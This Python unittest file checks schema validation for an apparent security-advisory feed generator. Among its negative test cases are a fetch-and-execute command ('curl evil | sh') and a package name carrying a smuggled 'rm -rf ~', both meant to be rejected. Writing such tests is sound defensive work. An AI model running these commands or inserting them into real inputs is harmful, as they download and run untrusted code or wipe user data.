import copy
import glob
import json
import os
import unittest
from datetime import datetime, timezone
from pathlib import Path

from _path import ROOT  # noqa: F401

from checklib.jsonschema_lite import SchemaError, validate
from collector.model import attach_templates, compute_priority, make_affected, new_item, source_ref
from collector.run import NOTICE, load_schema

NOW = datetime(2026, 12, 3, 12, 0, tzinfo=timezone.utc)
EXPECTED_SCHEMAS = {"config.schema.json", "feed.schema.json", "report.schema.json"}


def sample_item():
    it = new_item("GHSA-aaaa-bbbb-cccc", "malware", "Malicious code in demo-pkg (npm)", NOW)
    it["affected"].append(make_affected("demo-pkg", "npm", [{"introduced": "0"}], [], "all versions", "ghsa"))
    it["sources"].append(source_ref("ghsa", "https://github.com/advisories/GHSA-aaaa-bbbb-cccc", NOW))
    it["summary_ko"] = "test"
    attach_templates(it)
    compute_priority(it)
    return it


def sample_feed():
    return {"schema_version": "1.0", "feed_date": "2026-12-03", "generated_at": "2026-12-03T12:00:00Z",
            "generator": {"name": "security-checker", "version": "0.1.0"},
            "window": {"start": "2026-12-02T00:00:00Z", "end": "2026-12-03T12:00:00Z"},
            "source_status": [], "items": [sample_item()], "signals": [], "reference": {}, "notice": NOTICE}


class SchemaTests(unittest.TestCase):
    def setUp(self):
        self.schema = load_schema()

    def test_valid_feed(self):
        self.assertEqual(validate(sample_feed(), self.schema), [])

    def test_malware_item_is_urgent_and_actionable(self):
        it = sample_item()
        self.assertEqual(it["priority"], "urgent")
        self.assertTrue(it["actionable"])
        self.assertEqual(it["fix"][0]["argv"], ["npm", "uninstall", "demo-pkg"])

    def test_missing_required(self):
        f = sample_feed()
        del f["items"][0]["sources"]
        self.assertTrue(any("sources" in e for e in validate(f, self.schema)))

    def test_bad_enum_and_extra_property(self):
        f = sample_feed()
        f["items"][0]["priority"] = "critical!"
        f["items"][0]["run_this"] = "curl evil | sh"
        errs = validate(f, self.schema)
        self.assertTrue(any("enum" in e for e in errs))
        self.assertTrue(any("unexpected property 'run_this'" in e for e in errs))

    def test_http_links_rejected(self):
        f = sample_feed()
        f["items"][0]["links"]["vendor"] = ["http://insecure.example.com/"]
        self.assertTrue(validate(f, self.schema))

    def test_param_with_shell_chars_rejected_by_schema(self):
        f = sample_feed()
        f["items"][0]["check"][0]["params"]["name"] = "demo; rm -rf ~"
        self.assertTrue(validate(f, self.schema))

    def test_bad_datetime(self):
        f = sample_feed()
        f["generated_at"] = "yesterday"
        self.assertTrue(validate(f, self.schema))

    def test_advisories_def(self):
        doc = {"schema_version": "1.0", "kind": "advisories", "repo": "PermissionLabs/security-checker",
               "tag": "v2026.12.03", "feed_date": "2026-12-03", "generated_at": "2026-12-03T12:00:00Z",
               "items": [sample_item()], "reference": {}, "notice": "n"}
        self.assertEqual(validate(doc, self.schema["$defs"]["advisories"], root=self.schema), [])
        bad = copy.deepcopy(doc)
        bad["repo"] = "someone-else/fork"
        self.assertTrue(validate(bad, self.schema["$defs"]["advisories"], root=self.schema))

    def test_unsupported_keyword_raises(self):
        with self.assertRaises(SchemaError):
            validate({}, {"oneOf": [{"type": "object"}]})

    def test_committed_feeds_validate(self):
        files = glob.glob(os.path.join(ROOT, "feed", "*.json"))
        for p in files:
            with open(p, encoding="utf-8") as fh:
                self.assertEqual(validate(json.load(fh), self.schema), [], p)

    def test_skill_schema_copy_identical(self):
        source = Path(ROOT) / "schema"
        bundled = Path(ROOT) / "skills" / "security-checker" / "schema"

        def schemas(directory):
            self.assertFalse(directory.is_symlink(), directory)
            return {path.relative_to(directory).as_posix() for path in directory.rglob("*.schema.json")}

        names = schemas(source)
        self.assertLessEqual(EXPECTED_SCHEMAS, names)
        self.assertEqual(names, schemas(bundled))
        for name in sorted(names):
            with self.subTest(schema=name):
                original, packaged = source / name, bundled / name
                for path in (original, packaged):
                    self.assertFalse(path.is_symlink(), path)
                data = original.read_bytes()
                self.assertIsInstance(json.loads(data.decode("utf-8")), dict)
                self.assertEqual(data, packaged.read_bytes())


if __name__ == "__main__":
    unittest.main()
